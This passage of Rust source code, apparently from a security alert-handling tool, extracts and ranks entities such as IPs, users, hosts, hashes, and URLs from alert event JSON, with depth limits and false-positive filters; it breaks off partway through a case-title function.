// SPDX-License-Identifier: AGPL-3.0-or-later

//! Entity Extraction from Alert Events
//!
//! Extracts security-relevant entities (IPs, users, hosts, domains, hashes, etc.)
//! from alert matched_events for case enrichment.

use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::str::FromStr;

use crate::schema::{active_profile_from_env, EntityType, SchemaProfile, UdmProfile};
use crate::text_bounds::single_line;

/// Maximum JSON traversal depth for entity extraction and dotted path lookups.
/// Prevents stack exhaustion on adversarial deeply nested payloads (`NAN-6279`).
pub const MAX_ENTITY_JSON_DEPTH: usize = 32;

/// True when a candidate entity string is non-empty and not a placeholder (`-` / `null`)
/// once whitespace and control characters are collapsed to a single line.
pub fn is_valid_entity_value(s: &str) -> bool {
    let visible = single_line(s);
    !visible.is_empty() && visible != "-" && !visible.eq_ignore_ascii_case("null")
}

/// Collect all string values reachable at dotted `path` in a JSON object map,
/// supporting flat dotted keys (`"actor.user.name"`), nested OCSF objects
/// (`{"actor":{"user":{"name":"..."}}}`), partially flattened objects
/// (`{"actor.user":{"name":"..."}}`), and arrays of strings/objects (`email.to`).
///
/// Enforces [`MAX_ENTITY_JSON_DEPTH`] to prevent stack overflow on deeply nested inputs.
pub fn lookup_dotted_strings_in_map<'a>(
    map: &'a serde_json::Map<String, serde_json::Value>,
    path: &str,
    out: &mut Vec<&'a str>,
) {
    let segs: Vec<&str> = path.split('.').collect();
    walk_map_dotted(map, &segs, 0, out);
}

/// Collect all string values reachable at dotted `path` in a JSON value (`Object` or `Array`).
///
/// Shared single source of truth used by case grouping, case title rendering, and
/// signal lane partitioning so flat/nested/partially-flattened/array fields and depth
/// bounds behave identically across the pipeline (`NAN-6279`).
pub fn lookup_dotted_strings<'a>(
    value: &'a serde_json::Value,
    path: &str,
    out: &mut Vec<&'a str>,
) {
    let segs: Vec<&str> = path.split('.').collect();
    walk_value_dotted(value, &segs, 0, out);
}

fn collect_dotted_strings<'a>(v: &'a serde_json::Value, depth: usize, out: &mut Vec<&'a str>) {
    if depth >= MAX_ENTITY_JSON_DEPTH {
        return;
    }
    match v {
        serde_json::Value::String(s) => out.push(s.as_str()),
        serde_json::Value::Array(items) => {
            for item in items {
                collect_dotted_strings(item, depth + 1, out);
            }
        }
        _ => {}
    }
}

fn walk_map_dotted<'a>(
    map: &'a serde_json::Map<String, serde_json::Value>,
    segs: &[&str],
    depth: usize,
    out: &mut Vec<&'a str>,
) {
    if segs.is_empty() || depth >= MAX_ENTITY_JSON_DEPTH {
        return;
    }
    // Try longest dotted prefix first (flat promoted key wins when populated),
    // then also descend into partially-flattened or fully-nested objects.
    for split in (1..=segs.len()).rev() {
        let key = if split == 1 {
            std::borrow::Cow::Borrowed(segs[0])
        } else {
            std::borrow::Cow::Owned(segs[..split].join("."))
        };
        if let Some(child) = map.get(key.as_ref()) {
            if split == segs.len() {
                collect_dotted_strings(child, depth + 1, out);
            } else {
                walk_value_dotted(child, &segs[split..], depth + 1, out);
            }
        }
    }
}

fn walk_value_dotted<'a>(
    v: &'a serde_json::Value,
    segs: &[&str],
    depth: usize,
    out: &mut Vec<&'a str>,
) {
    if depth >= MAX_ENTITY_JSON_DEPTH {
        return;
    }
    match v {
        serde_json::Value::Array(items) => {
            for item in items {
                walk_value_dotted(item, segs, depth + 1, out);
            }
        }
        serde_json::Value::Object(map) => walk_map_dotted(map, segs, depth, out),
        _ => {}
    }
}

/// True when `path` / `leaf` refers to an opaque UID field (e.g. `actor.user.uid`,
/// `device.uid`, `user_uid`) that should rank after human-readable name/email/hostname fields.
fn is_uid_entity_field(path: &str, leaf: &str) -> bool {
    path == "uid" || path.ends_with(".uid") || leaf == "uid" || leaf.ends_with("_uid")
}

/// Schema-aware entity-field candidates for case grouping & signal lane partitioning
/// (`NAN-1296` / `NAN-6279`).
///
/// Returns every field `profile` marks with `target` entity type, ranking human-readable
/// source/primary fields ahead of destination fields and opaque `.uid`/`_uid` identifiers.
/// For `EntityType::User`, appends structured email/sender fallback fields (`sender`,
/// `recipient`, `email.from`, `email.to`, `actor.user.email_addr`, `user.email_addr` if
/// not already listed) so email-only alerts group deterministically without scraping
/// free-text blobs (`raw_data` / `message`).
pub fn entity_field_candidates_for(
    profile: &dyn SchemaProfile,
    target: EntityType,
) -> Vec<&'static str> {
    let mut fields: Vec<&'static str> = profile
        .fields()
        .iter()
        .filter(|f| f.entity_type == Some(target))
        .map(|f| f.name)
        .collect();
    // Destination-side fields rank after source/primary ones, and opaque `.uid` / `_uid`
    // identifiers rank after human-readable name/email/hostname fields; a stable sort
    // preserves the profile's declared order within each rank group.
    fields.sort_by_key(|f| {
        let leaf = f.rsplit('.').next().unwrap_or(f);
        let is_uid = usize::from(is_uid_entity_field(f, leaf));
        let is_dest = usize::from(f.contains("dst") || f.contains("dest"));
        (is_uid, is_dest)
    });
    if target == EntityType::User {
        // Structured email/sender fallbacks (never free-text regex scraping).
        for fallback in [
            "actor.user.email_addr",
            "user.email_addr",
            "email.from",
            "email.to",
            "sender",
            "recipient",
        ] {
            if !fields.contains(&fallback) {
                fields.push(fallback);
            }
        }
    }
    fields
}

/// Resolve the grouping-entity value for an entity match type (`host` / `user` / `ip`)
/// from an alert's `matched_events` against `profile`.
///
/// Single source of truth for case grouping keys, templated case titles, and signal
/// lane partitioning (`NAN-5720` / `NAN-6279`). Only reads structured schema/email
/// fields — never free-text regex hits from `raw_data` or `message`.
pub fn resolve_grouping_entity_value(
    events: &serde_json::Value,
    match_type: &str,
    profile: &dyn SchemaProfile,
) -> Option<String> {
    let target = match match_type {
        "host" => EntityType::Host,
        "user" => EntityType::User,
        "ip" => EntityType::Ip,
        _ => return None,
    };
    let fields = entity_field_candidates_for(profile, target);
    let events_to_check: Vec<&serde_json::Value> = match events {
        serde_json::Value::Array(arr) => arr.iter().collect(),
        serde_json::Value::Object(_) => vec![events],
        _ => return None,
    };

    let mut candidates = Vec::new();
    for field in &fields {
        for event in &events_to_check {
            candidates.clear();
            lookup_dotted_strings(event, field, &mut candidates);
            for s in &candidates {
                if is_valid_entity_value(s) {
                    return Some((*s).to_string());
                }
            }
        }
    }
    None
}

/// An extracted entity from alert events
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
pub struct ExtractedEntity {
    pub entity_type: String,
    pub value: String,
}

/// Entity extractor for parsing entities from JSON events
pub struct EntityExtractor {
    ip_regex: Regex,
    ipv6_candidate_regex: Regex,
    domain_regex: Regex,
    email_regex: Regex,
    md5_regex: Regex,
    sha1_regex: Regex,
    sha256_regex: Regex,
    url_regex: Regex,
}

impl Default for EntityExtractor {
    fn default() -> Self {
        Self::new()
    }
}

impl EntityExtractor {
    pub fn new() -> Self {
        Self {
            // IPv4 pattern
            ip_regex: Regex::new(r"\b(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\b").unwrap(),
            // Candidate IPv6 token (contains at least two colons); validated with `Ipv6Addr::from_str`.
            ipv6_candidate_regex: Regex::new(r"[0-9a-fA-F:]*:[0-9a-fA-F:]*:[0-9a-fA-F:.]*").unwrap(),
            // Domain pattern (basic)
            domain_regex: Regex::new(r"\b(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}\b").unwrap(),
            // Email pattern
            email_regex: Regex::new(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b").unwrap(),
            // MD5 hash (32 hex chars)
            md5_regex: Regex::new(r"\b[a-fA-F0-9]{32}\b").unwrap(),
            // SHA1 hash (40 hex chars)
            sha1_regex: Regex::new(r"\b[a-fA-F0-9]{40}\b").unwrap(),
            // SHA256 hash (64 hex chars)
            sha256_regex: Regex::new(r"\b[a-fA-F0-9]{64}\b").unwrap(),
            // URL pattern (simplified)
            url_regex: Regex::new(r"https?://\S+").unwrap(),
        }
    }

    /// Extract all entities from matched events JSON
    pub fn extract_from_events(&self, events: &serde_json::Value) -> Vec<ExtractedEntity> {
        let mut seen = HashSet::new();
        let mut ordered = Vec::new();
        // Opaque `.uid` / `_uid` user & host values are buffered separately and
        // appended AFTER primary entities so human-readable names/emails/hostnames
        // ALWAYS win in `get_primary_entity` and `extract_grouping_key` regardless
        // of JSON key alphabetical order (`NAN-6279`).
        let mut uid_seen = HashSet::new();
        let mut uid_ordered = Vec::new();

        // NAN-1296: classify host/user/ip fields via the ACTIVE schema profile's
        // entity_type (not a hardcoded name list), so any promoted entity field —
        // OCSF device.hostname / src_endpoint.ip, UDM dvc / dvc_ip / user_name,
        // and any future field — is recognized automatically.
        let profile = active_profile_from_env()
            .unwrap_or_else(|_| std::sync::Arc::new(UdmProfile::new()));

        // Process the events array or single event
        match events {
            serde_json::Value::Array(arr) => {
                for event in arr {
                    self.extract_from_value(
                        event,
                        "",
                        "",
                        0,
                        &mut seen,
                        &mut ordered,
                        &mut uid_seen,
                        &mut uid_ordered,
                        profile.as_ref(),
                    );
                }
            }
            serde_json::Value::Object(_) => {
                self.extract_from_value(
                    events,
                    "",
                    "",
                    0,
                    &mut seen,
                    &mut ordered,
                    &mut uid_seen,
                    &mut uid_ordered,
                    profile.as_ref(),
                );
            }
            _ => {}
        }

        for uid_entity in uid_ordered {
            if seen.insert(uid_entity.clone()) {
                ordered.push(uid_entity);
            }
        }

        ordered
    }

    fn record_entity(
        seen: &mut HashSet<ExtractedEntity>,
        ordered: &mut Vec<ExtractedEntity>,
        entity_type: &str,
        value: String,
    ) {
        let entity = ExtractedEntity {
            entity_type: entity_type.to_string(),
            value,
        };
        if seen.insert(entity.clone()) {
            ordered.push(entity);
        }
    }

    /// Extract entities from a single JSON value (recursive), tracking the full
    /// dotted OCSF path (`parent.child`) alongside the bare leaf key (for flat/UDM
    /// compatibility). Enforces [`MAX_ENTITY_JSON_DEPTH`] to prevent stack overflow.
    #[allow(clippy::too_many_arguments)]
    fn extract_from_value(
        &self,
        value: &serde_json::Value,
        path_prefix: &str,
        leaf_key: &str,
        depth: usize,
        seen: &mut HashSet<ExtractedEntity>,
        ordered: &mut Vec<ExtractedEntity>,
        uid_seen: &mut HashSet<ExtractedEntity>,
        uid_ordered: &mut Vec<ExtractedEntity>,
        profile: &dyn SchemaProfile,
    ) {
        if depth >= MAX_ENTITY_JSON_DEPTH {
            return;
        }
        match value {
            serde_json::Value::Object(map) => {
                for (key, val) in map {
                    let lower_key = key.to_lowercase();
                    let full_path = if path_prefix.is_empty() {
                        lower_key.clone()
                    } else {
                        format!("{path_prefix}.{lower_key}")
                    };
                    // Check scalar values directly by full dotted path & leaf key
                    self.extract_by_field_name(
                        &full_path,
                        &lower_key,
                        val,
                        seen,
                        ordered,
                        uid_seen,
                        uid_ordered,
                        profile,
                    );
                    // Recursively process nested values
                    self.extract_from_value(
                        val,
                        &full_path,
                        &lower_key,
                        depth + 1,
                        seen,
                        ordered,
                        uid_seen,
                        uid_ordered,
                        profile,
                    );
                }
            }
            serde_json::Value::Array(arr) => {
                for item in arr {
                    // Scalar array elements (e.g. `email.to: ["dan@nano.rs"]`,
                    // `file.hashes.value: ["<sha256>"]`) inherit the array field's path.
                    if matches!(
                        item,
                        serde_json::Value::String(_) | serde_json::Value::Number(_)
                    ) && !path_prefix.is_empty()
                    {
                        self.extract_by_field_name(
                            path_prefix,
                            leaf_key,
                            item,
                            seen,
                            ordered,
                            uid_seen,
                            uid_ordered,
                            profile,
                        );
                    }
                    self.extract_from_value(
                        item,
                        path_prefix,
                        leaf_key,
                        depth + 1,
                        seen,
                        ordered,
                        uid_seen,
                        uid_ordered,
                        profile,
                    );
                }
            }
            serde_json::Value::String(s) => {
                // Extract entities from string values using regex (field-aware to avoid
                // false MD5 hash hits on 32-hex IDs/UUIDs and raw JSON blobs).
                self.extract_from_string_for_field(path_prefix, leaf_key, s, seen, ordered);
            }
            _ => {}
        }
    }

    /// Extract entities based on known field names (full dotted OCSF path first,
    /// with leaf-key fallback for flat/UDM compatibility).
    #[allow(clippy::too_many_arguments)]
    fn extract_by_field_name(
        &self,
        full_path: &str,
        leaf_key: &str,
        value: &serde_json::Value,
        seen: &mut HashSet<ExtractedEntity>,
        ordered: &mut Vec<ExtractedEntity>,
        uid_seen: &mut HashSet<ExtractedEntity>,
        uid_ordered: &mut Vec<ExtractedEntity>,
        profile: &dyn SchemaProfile,
    ) {
        let raw_val = match value {
            serde_json::Value::String(s) => s.as_str(),
            serde_json::Value::Number(n) => {
                let s = n.to_string();
                return self.extract_by_field_str(
                    full_path,
                    leaf_key,
                    &s,
                    seen,
                    ordered,
                    uid_seen,
                    uid_ordered,
                    profile,
                );
            }
            _ => return,
        };
        self.extract_by_field_str(
            full_path,
            leaf_key,
            raw_val,
            seen,
            ordered,
            uid_seen,
            uid_ordered,
            profile,
        );
    }

    #[allow(clippy::too_many_arguments)]
    fn extract_by_field_str(
        &self,
        full_path: &str,
        leaf_key: &str,
        raw_val: &str,
        seen: &mut HashSet<ExtractedEntity>,
        ordered: &mut Vec<ExtractedEntity>,
        uid_seen: &mut HashSet<ExtractedEntity>,
        uid_ordered: &mut Vec<ExtractedEntity>,
        profile: &dyn SchemaProfile,
    ) {
        let trimmed = raw_val.trim();
        if trimmed.is_empty() || trimmed == "-" || trimmed.eq_ignore_ascii_case("null") {
            return;
        }
        let string_val = trimmed.to_string();
        let is_uid_field = is_uid_entity_field(full_path, leaf_key);

        // Classify via the ACTIVE schema profile's entity_type (NAN-1296 / NAN-6279)
        // using the full dotted path first (e.g. `actor.user.name`, `src_endpoint.ip`,
        // `device.hostname`, `file.hashes.value`, `process.name`), falling back to
        // `leaf_key` for flat/UDM compatibility (`dvc`, `src_ip`, `user_name`, …).
        let schema_entity_type = profile.entity_type(full_path).or_else(|| {
            if full_path != leaf_key {
                profile.entity_type(leaf_key)
            } else {
                None
            }
        });

        match schema_entity_type {
            Some(EntityType::User)
                if !self.looks_like_ip(&string_val)
                    && !self.looks_like_hash(&string_val)
                    && self.looks_like_username(&string_val) =>
            {
                if is_uid_field {
                    Self::record_entity(uid_seen, uid_ordered, "user", string_val.clone());
                } else {
                    Self::record_entity(seen, ordered, "user", string_val.clone());
                }
            }
            Some(EntityType::Host)
                if !self.looks_like_ip(&string_val)
                    && !self.looks_like_hash(&string_val)
                    && self.looks_like_hostname(&string_val) =>
            {
                if is_uid_field {
                    Self::record_entity(uid_seen, uid_ordered, "host", string_val.clone());
                } else {
                    Self::record_entity(seen, ordered, "host", string_val.clone());
                }
            }
            Some(EntityType::Ip) => {
                if let Ok(addr) = IpAddr::from_str(&string_val) {
                    if !addr.is_unspecified() {
                        // Canonicalize parsed IPs (RFC 5952 lowercase compressed for IPv6).
                        Self::record_entity(seen, ordered, "ip", addr.to_string());
                    }
                }
            }
            Some(EntityType::Domain)
                if !self.looks_like_ip(&string_val) && self.looks_like_domain(&string_val) =>
            {
                Self::record_entity(seen, ordered, "domain", string_val.to_lowercase());
            }
            Some(EntityType::Hash) if self.looks_like_hash(&string_val) => {
                Self::record_entity(seen, ordered, "hash", string_val.to_lowercase());
            }
            Some(EntityType::Url)
                if string_val.starts_with("http://") || string_val.starts_with("https://") =>
            {
                Self::record_entity(seen, ordered, "url", string_val.clone());
            }
            Some(EntityType::Process) if self.looks_like_process(&string_val) => {
                Self::record_entity(seen, ordered, "process", string_val.clone());
            }
            Some(EntityType::File) if string_val.len() > 1 => {
                Self::record_entity(seen, ordered, "file", string_val.clone());
            }
            _ => {}
        }

        // Domain fields — OCSF dotted paths + UDM column names
        if matches!(
            full_path,
            "url_domain"
                | "sender_domain"
                | "recipient_domain"
                | "http_request.url.hostname"
                | "url.hostname"
                | "query.hostname"
        ) || matches!(
            leaf_key,
            "url_domain" | "sender_domain" | "recipient_domain"
        ) {
            if !self.looks_like_ip(&string_val) && self.looks_like_domain(&string_val) {
                Self::record_entity(seen, ordered, "domain", string_val.to_lowercase());
            }
        }

        // Hash fields — UDM column names + OCSF promoted/nested hash paths (NAN-1291 / NAN-6279).
        if matches!(
            full_path,
            "file_hash"
                | "process_hash"
                | "file.hashes.sha256"
                | "file.hashes.sha1"
                | "file.hashes.md5"
                | "file.hashes.value"
                | "process.file.hashes.sha256"
                | "process.file.hashes.sha1"
                | "process.file.hashes.md5"
                | "process.file.hashes.value"
                | "actor.process.file.hashes.sha256"
                | "actor.process.file.hashes.sha1"
                | "actor.process.file.hashes.md5"
                | "actor.process.file.hashes.value"
        ) || matches!(leaf_key, "file_hash" | "process_hash")
        {
            if self.looks_like_hash(&string_val) {
                Self::record_entity(seen, ordered, "hash", string_val.to_lowercase());
            }
        }

        // URL fields — UDM column name + OCSF promoted URL strings (NAN-1291).
        if matches!(
            full_path,
            "url" | "url.url_string" | "http_request.url.url_string"
        ) || leaf_key == "url"
        {
            if string_val.starts_with("http://") || string_val.starts_with("https://") {
                Self::record_entity(seen, ordered, "url", string_val.clone());
            }
        }

        // Process fields — exact UDM column names + OCSF process paths
        if matches!(
            full_path,
            "command_line"
                | "process_name"
                | "parent_command_line"
                | "parent_process_name"
                | "process.name"
                | "actor.process.name"
                | "process.cmd_line"
                | "actor.process.cmd_line"
                | "process.parent_process.name"
                | "process.parent_process.cmd_line"
        ) || matches!(
            leaf_key,
            "command_line" | "process_name" | "parent_command_line" | "parent_process_name"
        ) {
            if self.looks_like_process(&string_val) {
                Self::record_entity(seen, ordered, "process", string_val.clone());
            }
        }

        // File fields — UDM column names + OCSF file paths
        if matches!(
            full_path,
            "file_path"
                | "file_name"
                | "process_path"
                | "parent_process_path"
                | "file.path"
                | "file.name"
                | "process.file.path"
                | "actor.process.file.path"
                | "module.file.name"
                | "module.file.path"
        ) || matches!(
            leaf_key,
            "file_path" | "file_name" | "process_path" | "parent_process_path"
        ) {
            if string_val.len() > 1 {
                Self::record_entity(seen, ordered, "file", string_val.clone());
            }
        }

        // Email fields — UDM sender/recipient + OCSF email fields
        if matches!(
            full_path,
            "sender"
                | "recipient"
                | "actor.user.email_addr"
                | "user.email_addr"
                | "email.from"
                | "email.to"
        ) || matches!(leaf_key, "sender" | "recipient")
        {
            if string_val.contains('@') {
                Self::record_entity(seen, ordered, "email", string_val.to_lowercase());
            }
        }
    }

    fn is_hash_field(full_path: &str, leaf_key: &str) -> bool {
        const HASH_TOKENS: &[&str] = &[
            "hash", "md5", "sha1", "sha256", "sha512", "digest", "checksum", "imphash", "ja3",
            "ja4",
        ];
        HASH_TOKENS
            .iter()
            .any(|tok| full_path.contains(tok) || leaf_key.contains(tok))
    }

    /// True when the field holds an opaque identifier (UUID/32-hex account/store/user/
    /// resource/request/metadata ID) that must NEVER be misclassified as an MD5/SHA hash.
    fn is_non_hash_id_field(full_path: &str, leaf_key: &str) -> bool {
        if Self::is_hash_field(full_path, leaf_key) {
            return false;
        }
        if matches!(
            leaf_key,
            "id" | "uid"
                | "guid"
                | "uuid"
                | "tag"
                | "etag"
                | "token"
                | "nonce"
                | "secret"
                | "key"
                | "cf_ray"
                | "cf-ray"
                | "traceparent"
                | "account_tag"
                | "store_id"
                | "correlation_uid"
                | "event_code"
        ) {
            return true;
        }
        const ID_SUFFIXES: &[&str] = &[
            "_id", "_uid", "_guid", "_uuid", "_tag", "_token", "_nonce", "_key", "_secret", "_ray",
        ];
        if ID_SUFFIXES.iter().any(|s| leaf_key.ends_with(s)) {
            return true;
        }
        full_path.split('.').any(|seg| {
            matches!(seg, "id" | "uid" | "guid" | "uuid" | "account_tag" | "store_id")
        })
    }

    /// True for raw JSON / unparsed event blobs (`raw_data`, `_raw`, or serialized JSON text)
    /// where blind 32-hex regex scanning would misclassify opaque IDs as MD5 hashes.
    fn is_raw_or_json_blob(full_path: &str, value: &str) -> bool {
        if matches!(full_path, "raw_data" | "_raw" | "raw")
            || full_path.starts_with("raw_data.")
            || full_path.starts_with("_raw.")
        {
            return true;
        }
        let trimmed = value.trim();
        (trimmed.starts_with('{') && trimmed.ends_with('}'))
            || (trimmed.starts_with('[') && trimmed.ends_with(']'))
    }

    fn text_mentions_hash_context(s: &str) -> bool {
        let lower = s.to_ascii_lowercase();
        lower.contains("md5")
            || lower.contains("hash")
            || lower.contains("digest")
            || lower.contains("checksum")
    }

    /// Extract entities from a string using regex patterns (field-aware to avoid
    /// false MD5/SHA hits on opaque 32-hex IDs and raw JSON blobs).
    fn extract_from_string_for_field(
        &self,
        full_path: &str,
        leaf_key: &str,
        s: &str,
        seen: &mut HashSet<ExtractedEntity>,
        ordered: &mut Vec<ExtractedEntity>,
    ) {
        // Extract IPv4 addresses
        for cap in self.ip_regex.find_iter(s) {
            let ip = cap.as_str().to_string();
            // Skip private/local IPs that are likely noise
            if !self.is_private_ip(&ip) {
                Self::record_entity(seen, ordered, "ip", ip);
            }
        }

        // Extract global unicast (or public IPv4-mapped) IPv6 addresses cleanly:
        // trim trailing sentence `.` or single `:` (preserving `::`), validate via
        // `Ipv6Addr::from_str`, require public global unicast / public IPv4-mapped,
        // and emit canonical RFC 5952 lowercase compressed representation (`NAN-6279`).
        let bytes = s.as_bytes();
        for mat in self.ipv6_candidate_regex.find_iter(s) {
            let before_ok = mat.start() == 0
                || !matches!(
                    bytes[mat.start() - 1],
                    b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'-' | b'_' | b'.'
                );
            let after_ok = mat.end() == bytes.len()
                || !matches!(
                    bytes[mat.end()],
                    b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'-' | b'_' | b'.'
                );
            if !before_ok || !after_ok {
                continue;
            }
            let mut cand = mat.as_str().trim_end_matches('.');
            if cand.ends_with(':') && !cand.ends_with("::") {
                cand = &cand[..cand.len() - 1];
            }
            if let Ok(v6) = Ipv6Addr::from_str(cand) {
                if Self::is_public_global_ipv6(v6) {
                    Self::record_entity(seen, ordered, "ip", v6.to_string());
                }
            }
        }

        // Extract URLs (before domains to avoid duplicates)
        for cap in self.url_regex.find_iter(s) {
            Self::record_entity(seen, ordered, "url", cap.as_str().to_string());
        }

        // Skip regex hash scanning on non-hash ID fields (`uid`, `id`, `account_tag`,
        // `store_id`, `owner.id`, `resource.id`, `request.uid`, `metadata.uid`, etc.)
        // and raw JSON blobs (`raw_data`, `_raw`, `{...}`) so 32-hex cloud/SaaS IDs
        // are NEVER misclassified as MD5 hashes (NAN-6279).
        let skip_hashes =
            Self::is_non_hash_id_field(full_path, leaf_key) || Self::is_raw_or_json_blob(full_path, s);
        if !skip_hashes {
            // Extract SHA256 hashes (most specific first)
            for cap in self.sha256_regex.find_iter(s) {
                Self::record_entity(seen, ordered, "hash", cap.as_str().to_lowercase());
            }

            // Extract SHA1 hashes (skip if already matched as SHA256)
            for cap in self.sha1_regex.find_iter(s) {
                Self::record_entity(seen, ordered, "hash", cap.as_str().to_lowercase());
            }

            // Extract MD5 (32-hex) hashes ONLY when the field is a hash field OR the
            // string itself carries hash context (`md5`/`hash`/`digest`/`checksum`) —
            // bare 32-hex tokens in arbitrary unmapped fields are overwhelmingly IDs.
            if Self::is_hash_field(full_path, leaf_key) || Self::text_mentions_hash_context(s) {
                for cap in self.md5_regex.find_iter(s) {
                    Self::record_entity(seen, ordered, "hash", cap.as_str().to_lowercase());
                }
            }
        }

        // Extract emails
        for cap in self.email_regex.find_iter(s) {
            Self::record_entity(seen, ordered, "email", cap.as_str().to_lowercase());
        }
    }

    fn looks_like_ip(&self, s: &str) -> bool {
        IpAddr::from_str(s.trim()).is_ok()
    }

    fn looks_like_domain(&self, s: &str) -> bool {
        self.domain_regex.is_match(s) && s.contains('.')
    }

    fn looks_like_hash(&self, s: &str) -> bool {
        let len = s.len();
        (len == 32 || len == 40 || len == 64) && s.chars().all(|c| c.is_ascii_hexdigit())
    }

    /// Check if a value looks like a valid hostname (not just a number or very short)
    fn looks_like_hostname(&self, s: &str) -> bool {
        // Must be at least 2 characters
        if s.len() < 2 {
            return false;
        }
        // Must not be just digits (likely an ID field)
        if s.chars().all(|c| c.is_ascii_digit()) {
            return false;
        }
        // Must not be common placeholder values
        let lower = s.to_lowercase();
        if lower == "localhost" || lower == "unknown" || lower == "none" || lower == "n/a" {
            return false;
        }
        true
    }

    /// Check if a value looks like a valid username (not just a number)
    fn looks_like_username(&self, s: &str) -> bool {
        // Must be at least 2 characters
        if s.len() < 2 {
            return false;
        }
        // Must not be just digits (likely an ID field)
        if s.chars().all(|c| c.is_ascii_digit()) {
            return false;
        }
        // Reject Windows SIDs (S-1-5-21-...)
        if s.starts_with("S-1-") {
            return false;
        }
        // Must not be common system/placeholder values
        let lower = s.to_lowercase();
        if matches!(
            lower.as_str(),
            "system"
                | "unknown"
                | "none"
                | "n/a"
                | "null"
                | "-"
                | "local service"
                | "network service"
                | "anonymous logon"
                | "window manager\\dwm-1"
                | "font driver host\\umfd-0"
        ) {
            return false;
        }
        // Reject machine accounts (trailing $) — these are computer accounts, not humans
        if s.ends_with('$') {
            return false;
        }
        true
    }

    /// Check if a value looks like a process name or command line
    fn looks_like_process(&self, s: &str) -> bool {
        // Reject pure numbers (PIDs)
        if s.chars().all(|c| c.is_ascii_digit()) {
            return false;
        }
        // Must contain at least one alpha character
        if !s.chars().any(|c| c.is_ascii_alphabetic()) {
            return false;
        }
        // Reject timestamps (ISO 8601-ish patterns: YYYY-MM-DD...)
        if s.len() > 10
            && s.as_bytes().iter().take(4).all(|b| b.is_ascii_digit())
            && s.as_bytes().get(4) == Some(&b'-')
        {
            return false;
        }
        // Reject hex-only strings that look like hashes/GUIDs
        if self.looks_like_hash(s) {
            return false;
        }
        let trimmed = s.trim();
        if trimmed.len() >= 32 && trimmed.chars().all(|c| c.is_ascii_hexdigit()) {
            return false;
        }
        // Reject common metadata values that leak from adjacent fields
        let lower = s.to_lowercase();
        if matches!(
            lower.as_str(),
            "high"
                | "low"
                | "medium"
                | "critical"
                | "informational"
                | "system"
                | "none"
                | "n/a"
                | "null"
                | "-"
                | "true"
                | "false"
        ) {
            return false;
        }
        // Reject Windows token/privilege metadata
        if lower.starts_with("token")
            || lower.starts_with("%%")
            || (lower.starts_with("se") && lower.ends_with("privilege"))
        {
            return false;
        }
        // Must be at least 2 characters
        if s.len() < 2 {
            return false;
        }
        true
    }

    fn is_private_ipv4(v4: Ipv4Addr) -> bool {
        v4.is_private()
            || v4.is_loopback()
            || v4.is_link_local()
            || v4.is_unspecified()
            || v4.is_broadcast()
    }

    /// True for globally routable unicast IPv6 (`2000::/3`, excluding RFC 3849
    /// documentation range `2001:db8::/32`) or public IPv4-mapped `::ffff:x.y.z.w`.
    /// Used by free-text regex extraction to eliminate false positives on non-global
    /// prefixes, hex/colon artifacts, and deprecated `::/96` IPv4-compatible addresses.
    fn is_public_global_ipv6(v6: Ipv6Addr) -> bool {
        let segs = v6.segments();
        if (segs[0] & 0xe000) == 0x2000 {
            if segs[0] == 0x2001 && segs[1] == 0x0db8 {
                return false;
            }
            return true;
        }
        if let Some(v4) = v6.to_ipv4_mapped() {
            return !Self::is_private_ipv4(v4);
        }
        false
    }

    fn is_private_ip(&self, ip: &str) -> bool {
        match IpAddr::from_str(ip.trim()) {
            Ok(IpAddr::V4(v4)) => Self::is_private_ipv4(v4),
            Ok(IpAddr::V6(v6)) => {
                if v6.is_loopback() || v6.is_unspecified() || v6.is_multicast() {
                    return true;
                }
                let segs = v6.segments();
                let first = segs[0];
                // fe80::/10 link-local or fc00::/7 Unique Local Address (ULA)
                if (first & 0xffc0) == 0xfe80 || (first & 0xfe00) == 0xfc00 {
                    return true;
                }
                if let Some(v4) = v6.to_ipv4_mapped() {
                    return Self::is_private_ipv4(v4);
                }
                // Deprecated IPv4-compatible IPv6 `::/96` (e.g. `::10.0.0.1`,
                // `::127.0.0.1`, `::192.168.1.1`) — treat as private/non-public.
                if segs[..6] == [0; 6] {
                    return true;
                }
                false
            }
            Err(_) => false,
        }
    }

    /// Get the primary entity (most significant) from extracted entities
    pub fn get_primary_entity(&self, entities: &[ExtractedEntity]) -> Option<ExtractedEntity> {
        // Priority: host > user > ip > domain > hash
        let priority = |e: &ExtractedEntity| match e.entity_type.as_str() {
            "host" => 1,
            "user" => 2,
            "ip" => 3,
            "domain" => 4,
            "hash" => 5,
            _ => 10,
        };

        entities.iter().min_by_key(|e| priority(e)).cloned()
    }

    /// Extract the grouping key based on grouping type
    pub fn extract_grouping_key(
        &self,
        events: &serde_json::Value,
        grouping_type: &str,
    ) -> Option<String> {
        let entities = self.extract_from_events(events);

        match grouping_type {
            "host" => entities
                .iter()
                .find(|e| e.entity_type == "host")
                .map(|e| e.value.clone()),
            "user" => entities
                .iter()
                .find(|e| e.entity_type == "user")
                .or_else(|| entities.iter().find(|e| e.entity_type == "email"))
                .map(|e| e.value.clone()),
            "ip" => entities
                .iter()
                .find(|e| e.entity_type == "ip")
                .map(|e| e.value.clone()),
            _ => None,
        }
    }

    /// Build a case title suffix from matched events using UDM fields
    ///
    /// Priority order for context:
    /// 1. user@host (e.g., "admin@WS-001")
    /// 2. user@src_ip (e.g., "admin@192.168.1.50")
    /// 3. src_host → dest_host (e.g., "WS-001 → SERVER01")
    /// 4. src_ip → dest_ip (e.g., "192.168.1.50 → 10.0.0.5")
    /// 5. Just user (e.g., "admin")
    /// 6. Just host (e.g., "WS-001")
    /// 7. Just IP (e.g., "192.168.1.50")
    pub fn build_title_suffix(&self, events: &serde_json::Value) -> Option<String> {
        // Get all UDM field values from events
        let fields = self.extract_udm_fields(events);

        let user = fields.get("user");
        let src_host = fields.get("src_host");
        let dest_host = fields.get("dest_host");
        let src_ip = fields.get("src_ip");
        let dest_ip = fields.get("dest_ip");

        // Build suffix based on what's available
        if let Some(u) = user {
            // User + location context
